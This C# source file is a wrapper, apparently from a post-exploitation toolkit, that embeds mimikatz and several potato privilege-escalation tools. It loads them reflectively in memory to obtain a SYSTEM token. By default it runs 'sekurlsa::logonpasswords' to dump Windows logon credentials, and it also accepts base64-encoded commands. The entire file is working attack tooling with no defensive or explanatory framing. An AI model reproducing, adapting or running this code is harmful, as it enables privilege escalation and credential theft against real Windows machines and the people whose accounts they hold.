// WsMimikatz.exe - GSL5-compatible in-process mimikatz wrapper for ws-next.
// Embeds MimikatzInProc.dll + powerkatz-64.dll + GodPotato/SharpEfsPotato/
// PrintNotifyPotato/SweetPotato/GslnRprn, starts the in-process job (GodPotato ->
// SYSTEM token -> reflective map powerkatz.dll) and polls until done, then prints
// the complete captured output. Built by scripts/build-postex.ps1.
using System;
using System.Collections;
using System.IO;
using System.Reflection;
using System.Text;
using System.Threading;

namespace WsMimikatz
{
    public class Program
    {
        private static Assembly ResolveAssembly(object sender, ResolveEventArgs args)
        {
            try
            {
                string simple = new AssemblyName(args.Name).Name;
                byte[] bytes = LoadResource(simple);
                if (bytes != null)
                {
                    return Assembly.Load(bytes);
                }
            }
            catch (Exception)
            {
            }
            return null;
        }

        private static byte[] LoadResource(string name)
        {
            Assembly self = Assembly.GetExecutingAssembly();
            string[] names = self.GetManifestResourceNames();
            string target = name + ".dll";
            for (int i = 0; i < names.Length; i++)
            {
                if (string.Equals(names[i], target, StringComparison.OrdinalIgnoreCase))
                {
                    using (Stream s = self.GetManifestResourceStream(names[i]))
                    {
                        if (s == null) return null;
                        using (MemoryStream ms = new MemoryStream())
                        {
                            byte[] buf = new byte[8192];
                            int n;
                            while ((n = s.Read(buf, 0, buf.Length)) > 0)
                            {
                                ms.Write(buf, 0, n);
                            }
                            return ms.ToArray();
                        }
                    }
                }
            }
            return null;
        }

        private static string Str(object v)
        {
            if (v == null) return "";
            byte[] b = v as byte[];
            if (b != null) return Encoding.Default.GetString(b);
            return v.ToString();
        }

        private static string InvokeRun(Type runType, Hashtable sessionTable, string action, string command, string channel, string lsafb)
        {
            Hashtable p = new Hashtable();
            p["sessionTable"] = sessionTable;
            p["action"] = Encoding.Default.GetBytes(action);
            p["command"] = Encoding.Default.GetBytes(command);
            p["channel"] = Encoding.Default.GetBytes(channel);
            p["lsafallback"] = Encoding.Default.GetBytes(lsafb);
            p["memfile"] = Encoding.Default.GetBytes("mem://pk");
            p["godfile"] = Encoding.Default.GetBytes("mem://god");
            p["efsfile"] = Encoding.Default.GetBytes("mem://efs");
            p["rprnfile"] = Encoding.Default.GetBytes("mem://rprn");
            p["pnfile"] = Encoding.Default.GetBytes("mem://pn");
            p["sweetfile"] = Encoding.Default.GetBytes("mem://sweet");
            object inst = Activator.CreateInstance(runType, true);
            MethodInfo eq = runType.GetMethod("Equals", new Type[] { typeof(object) });
            if (!object.ReferenceEquals(eq, null)) eq.Invoke(inst, new object[] { p });
            object ret = runType.GetMethod("ToString").Invoke(inst, null);
            string text = Str(p["result"]);
            if (text.Length == 0 && ret != null) text = Str(ret);
            return text;
        }

        public static int Main(string[] args)
        {
            try
            {
                Console.OutputEncoding = Encoding.UTF8;
            }
            catch (Exception)
            {
            }
            AppDomain.CurrentDomain.AssemblyResolve += ResolveAssembly;
            string command;
            try
            {
                if (args != null && args.Length >= 1 && args[0].Trim().Length > 0)
                {
                    command = Encoding.UTF8.GetString(Convert.FromBase64String(args[0].Trim()));
                }
                else
                {
                    command = "\"privilege::debug\" \"sekurlsa::logonpasswords\"";
                }
            }
            catch (Exception)
            {
                command = args != null && args.Length >= 1 ? args[0] : "\"privilege::debug\" \"sekurlsa::logonpasswords\"";
            }
            if (command.Trim().Length == 0)
            {
                command = "\"privilege::debug\" \"sekurlsa::logonpasswords\"";
            }
            string channel = args != null && args.Length >= 2 ? args[1] : "auto";
            string lsafb = args != null && args.Length >= 3 ? args[2] : "true";

            try
            {
                byte[] inprocBytes = LoadResource("MimikatzInProc");
                if (inprocBytes == null) return 3;
                byte[] godBytes = LoadResource("GodPotato");
                byte[] efsBytes = LoadResource("SharpEfsPotato");
                byte[] rprnBytes = LoadResource("GslnRprn");
                byte[] pnBytes = LoadResource("PrintNotifyPotato");
                byte[] sweetBytes = LoadResource("SweetPotato");
                byte[] pkBytes = LoadResource("powerkatz-64");
                Hashtable st = new Hashtable();
                if (godBytes != null) st["GodPotato.Run"] = Assembly.Load(godBytes);
                if (efsBytes != null) st["SharpEfsPotato.Run"] = Assembly.Load(efsBytes);
                if (pkBytes != null) st["mem://pk"] = new MemoryStream(pkBytes);
                if (godBytes != null) st["mem://god"] = new MemoryStream(godBytes);
                if (efsBytes != null) st["mem://efs"] = new MemoryStream(efsBytes);
                if (rprnBytes != null) st["mem://rprn"] = new MemoryStream(rprnBytes);
                if (pnBytes != null) st["mem://pn"] = new MemoryStream(pnBytes);
                if (sweetBytes != null) st["mem://sweet"] = new MemoryStream(sweetBytes);
                Assembly inproc = Assembly.Load(inprocBytes);
                Type runType = inproc.GetType("MimikatzInProc.Run", true);
                string outText = InvokeRun(runType, st, "start", command, channel, lsafb);
                if (outText.IndexOf("state=running") >= 0)
                {
                    for (int i = 0; i < 240; i++)
                    {
                        Thread.Sleep(250);
                        outText = InvokeRun(runType, st, "poll", command, channel, lsafb);
                        if (outText.IndexOf("state=running") < 0)
                        {
                            break;
                        }
                    }
                }
                Console.Write(outText == null ? "" : outText);
                return 0;
            }
            catch (Exception e)
            {
                Exception inner = e is TargetInvocationException && e.InnerException != null ? e.InnerException : e;
                Console.WriteLine("[!] WsMimikatz error: " + inner);
                return 1;
            }
        }
    }
}
